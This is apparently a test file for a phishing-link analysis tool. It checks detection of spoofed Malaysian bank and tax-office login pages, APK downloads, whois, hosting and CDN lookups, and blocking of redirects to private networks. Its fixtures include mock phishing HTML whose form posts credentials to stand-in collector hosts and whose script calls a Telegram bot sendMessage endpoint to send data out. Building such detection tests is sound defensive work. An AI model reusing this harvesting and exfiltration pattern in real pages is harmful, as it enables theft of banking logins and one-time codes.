import test from 'node:test';
import assert from 'node:assert/strict';
import { pageClues, inspectDownload, enrich, validIp, cdnOf, ipInfo } from '../core/enrich.js';

test('page clues: login, OTP, IC, external form, Telegram bot, brand in title', () => {
  const html = `<html><head><title>Maybank2u | Log Masuk</title></head><body>
    <form action="https://collector.example.net/save.php"><input name="username"><input type="password" name="pw">
    <input name="tac_code" placeholder="TAC"><input name="no_kp"><input type="tel" name="phone"></form>
    <script>fetch("https://api.telegram.org/bot123:abc/sendMessage")</script></body></html>`;
  const c = pageClues(html, 'https://m2u-secure.example.com/login');
  assert.equal(c.title, 'Maybank2u | Log Masuk');
  assert.equal(c.titleBrand, 'maybank');
  for (const k of ['password', 'otp', 'ic', 'phone', 'telegram']) assert.ok(c[k], k);
  assert.equal(c.externalForm, 'collector.example.net');
  assert.ok(!c.card);
});

test('page clues: the real site is not flagged for its own name', () => {
  const c = pageClues('<title>Maybank2u</title><input type="password">', 'https://www.maybank2u.com.my/');
  assert.equal(c.titleBrand, '');
  const g = pageClues('<title>LHDN Semakan</title>', 'https://www.hasil.gov.my/');
  assert.equal(g.titleBrand, '');
  assert.equal(pageClues('<title>LHDN Semakan</title>', 'https://lhdn-semak.example.com/').titleBrand, 'LHDN');
});

test('downloads are recognised', () => {
  assert.deepEqual(inspectDownload('application/vnd.android.package-archive', '', 'https://x.example/a'), { filename: '', type: 'application/vnd.android.package-archive', apk: true });
  assert.equal(inspectDownload('application/octet-stream', 'attachment; filename="STR_2026.apk"', 'https://x.example/d').apk, true);
  assert.equal(inspectDownload('text/html', '', 'https://x.example/'), null);
});

test('a failed DNS service is not reported as a missing domain', async () => {
  const realFetch = globalThis.fetch;
  globalThis.fetch = async () => { throw new Error('offline'); };
  try {
    const down = await enrich('https://example.com/', {}, { resolve: async () => { throw new Error('network down'); }, fetchHop: async () => ({ status: 200, contentType: 'text/html', text: '' }) });
    assert.equal(down.dns.error, 'DNS lookup failed');
    const missing = await enrich('https://example.com/', {}, { resolve: async () => { throw Object.assign(new Error('x'), { code: 'ENOTFOUND' }); }, fetchHop: async () => ({ status: 200 }) });
    assert.equal(missing.dns.error, 'nodns');
  } finally { globalThis.fetch = realFetch; }
});

test('IP validation', () => {
  for (const ip of ['8.8.8.8', '2606:4700::1111']) assert.ok(validIp(ip), ip);
  for (const ip of ['', '999.1.1.1', 'abc', '1.2.3', '::1::2', 'localhost']) assert.ok(!validIp(ip), ip);
});

test('enrich follows redirects, reads the page and never follows into private networks', async () => {
  const realFetch = globalThis.fetch;
  globalThis.fetch = async url => {
    const u = String(url);
    if (u.startsWith('https://rdap.org/domain/')) return Response.json({ events: [{ eventAction: 'registration', eventDate: new Date(Date.now() - 3 * 864e5).toISOString() }],
      entities: [{ roles: ['registrar'], vcardArray: ['vcard', [['fn', {}, 'text', 'Cheap Registrar Ltd']]], entities: [{ roles: ['abuse'], vcardArray: ['vcard', [['email', {}, 'text', 'abuse@registrar.example']]] }] },
        { roles: ['registrant'], vcardArray: ['vcard', [['fn', {}, 'text', 'REDACTED FOR PRIVACY']]] }] });
    if (u.startsWith('https://rdap.org/ip/')) return Response.json({ name: 'HOSTNET-1', country: 'NL', startAddress: '203.0.113.0', endAddress: '203.0.113.255',
      entities: [{ roles: ['registrant'], vcardArray: ['vcard', [['fn', {}, 'text', 'Host Co B.V.'], ['adr', { label: 'Main St 1\n1000 AA Amsterdam\nNetherlands' }, 'text', ['', '', '', '', '', '', '']]]] },
        { roles: ['abuse'], vcardArray: ['vcard', [['email', {}, 'text', 'abuse@hostco.example']]] }] });
    if (u.startsWith('https://ipwho.is/')) return Response.json({ success: true, country: 'Netherlands', country_code: 'NL', city: 'Amsterdam', region: 'North Holland', latitude: 52.37, longitude: 4.89, connection: { asn: 64500, org: 'Host Co' } });
    throw new Error('unexpected fetch ' + u);
  };
  try {
    const hops = {
      'https://short.example/a': { status: 301, location: 'https://lhdn-semak.example.com/login' },
      'https://lhdn-semak.example.com/login': { status: 200, contentType: 'text/html', text: '<title>LHDN e-Filing</title><form action="https://grab.example.org/p"><input type="password"><input name="otp"></form>' },
    };
    const deps = {
      resolve: async (name, type) => type === 'A' ? ['203.0.113.7'] : [],
      fetchHop: async url => ({ location: '', contentType: '', disposition: '', text: '', ...hops[url] }),
    };
    const d = await enrich('https://short.example/a', {}, deps);
    assert.equal(d.redirects.hops.length, 2);
    assert.equal(d.redirects.page.titleBrand, 'LHDN');
    assert.ok(d.redirects.page.password && d.redirects.page.otp);
    assert.equal(d.redirects.page.externalForm, 'grab.example.org');
    assert.equal(d.whois.ageDays, 3);
    assert.equal(d.whois.registrarAbuse, 'abuse@registrar.example');
    assert.ok(d.whois.registrant.redacted);
    assert.equal(d.hosting.city, 'Amsterdam');
    assert.equal(d.hosting.net.org, 'Host Co B.V.');
    assert.equal(d.hosting.net.address, 'Main St 1, 1000 AA Amsterdam, Netherlands');
    assert.equal(d.hosting.net.abuse, 'abuse@hostco.example');
    assert.equal(d.final.registered, 'example.com');

    const priv = await enrich('http://10.0.0.1/admin', {}, deps);
    assert.match(priv.redirects.hops[0].error, /private/i);
    await assert.rejects(enrich('not a link', {}, deps), /notlink/);
    const redirToPrivate = await enrich('https://short.example/b', {}, { ...deps, fetchHop: async () => ({ status: 302, location: 'http://127.0.0.1:8080/' }) });
    assert.match(redirToPrivate.redirects.hops[1].error, /private/i);
  } finally {
    globalThis.fetch = realFetch;
  }
});

test('services that hide the real server are recognised', () => {
  assert.equal(cdnOf(13335), 'Cloudflare');
  assert.equal(cdnOf(undefined, 'Amazon.com, Inc.', 'CLOUDFRONT'), 'Amazon CloudFront');
  assert.equal(cdnOf(4788, 'TT DOTCOM SDN BHD', 'TTDOTCOM-MY'), '');
  assert.equal(cdnOf(undefined, 'Amazon.com, Inc.'), ''); // ordinary cloud hosting is a real location
});

test('ipInfo marks a Cloudflare address and keeps the registry country when location fails', async () => {
  const realFetch = globalThis.fetch;
  const deps = { resolve: async () => [] };
  try {
    globalThis.fetch = async u => String(u).includes('ipwho.is')
      ? Response.json({ success: true, country: 'United States', city: 'San Francisco', connection: { asn: 13335, org: 'Cloudflare, Inc.' } })
      : Response.json({ name: 'CLOUDFLARENET', country: 'US', entities: [] });
    assert.equal((await ipInfo('104.16.1.1', deps)).cdn, 'Cloudflare');
    globalThis.fetch = async u => String(u).includes('ipwho.is')
      ? Response.json({ success: false, message: 'Reached limit' })
      : Response.json({ name: 'TTDOTCOM-MY', country: 'MY', entities: [{ roles: ['registrant'], vcardArray: ['vcard', [['fn', {}, 'text', 'TT DOTCOM SDN BHD']]] }, { roles: ['abuse'], vcardArray: ['vcard', [['email', {}, 'text', 'abuse@time.com.my']]] }] });
    const t = await ipInfo('161.142.119.151', deps);
    assert.equal(t.cdn, '');
    assert.equal(t.net.country, 'MY');
    assert.equal(t.net.org, 'TT DOTCOM SDN BHD');
    assert.equal(t.net.abuse, 'abuse@time.com.my');
    assert.equal(t.error, 'Reached limit');
  } finally { globalThis.fetch = realFetch; }
});

test('ipinfo is used when a token is set, with Lite and ipwho.is as fallbacks', async () => {
  const realFetch = globalThis.fetch, asked = [];
  const deps = { resolve: async () => [] };
  const rdap = () => Response.json({ name: 'TTDOTCOM-MY', country: 'MY', entities: [] });
  try {
    globalThis.fetch = async u => { u = String(u); asked.push(u);
      if (u.startsWith('https://ipinfo.io/')) return Response.json({ ip: '161.142.119.151', hostname: 'host.time.net.my', city: 'Shah Alam', region: 'Selangor', country: 'MY', loc: '3.0733,101.5185', org: 'AS9930 TIME dotCom Berhad' });
      return rdap(); };
    const full = await ipInfo('161.142.119.151', deps, { IPINFO_TOKEN: 'tok' });
    assert.deepEqual([full.city, full.region, full.country, full.asn, full.org, full.lat, full.reverse], ['Shah Alam', 'Selangor', 'MY', 9930, 'TIME dotCom Berhad', 3.0733, 'host.time.net.my']);
    assert.ok(asked[0].includes('token=tok') && !asked.some(x => x.includes('ipwho.is')));

    asked.length = 0;
    globalThis.fetch = async u => { u = String(u); asked.push(u);
      if (u.startsWith('https://ipinfo.io/')) return new Response('{}', { status: 403 });
      if (u.startsWith('https://api.ipinfo.io/lite/')) return Response.json({ asn: 'AS13335', as_name: 'Cloudflare, Inc.', country_code: 'US', country: 'United States' });
      return rdap(); };
    const lite = await ipInfo('104.16.1.1', deps, { IPINFO_TOKEN: 'tok' });
    assert.deepEqual([lite.country, lite.asn, lite.city, lite.cdn], ['United States', 13335, '', 'Cloudflare']);
    asked.length = 0;
    await ipInfo('104.16.1.2', deps, { IPINFO_TOKEN: 'tok' });
    assert.ok(!asked.some(x => x.startsWith('https://ipinfo.io/')), 'a refused full-API token goes straight to Lite next time');

    asked.length = 0;
    globalThis.fetch = async u => { u = String(u); asked.push(u);
      return u.includes('ipwho.is') ? Response.json({ success: true, country: 'Malaysia', city: 'Ipoh', connection: { asn: 4788, org: 'TM' } }) : rdap(); };
    assert.equal((await ipInfo('118.100.233.74', deps)).city, 'Ipoh');
    assert.ok(!asked.some(x => x.includes('ipinfo')));
  } finally { globalThis.fetch = realFetch; }
});
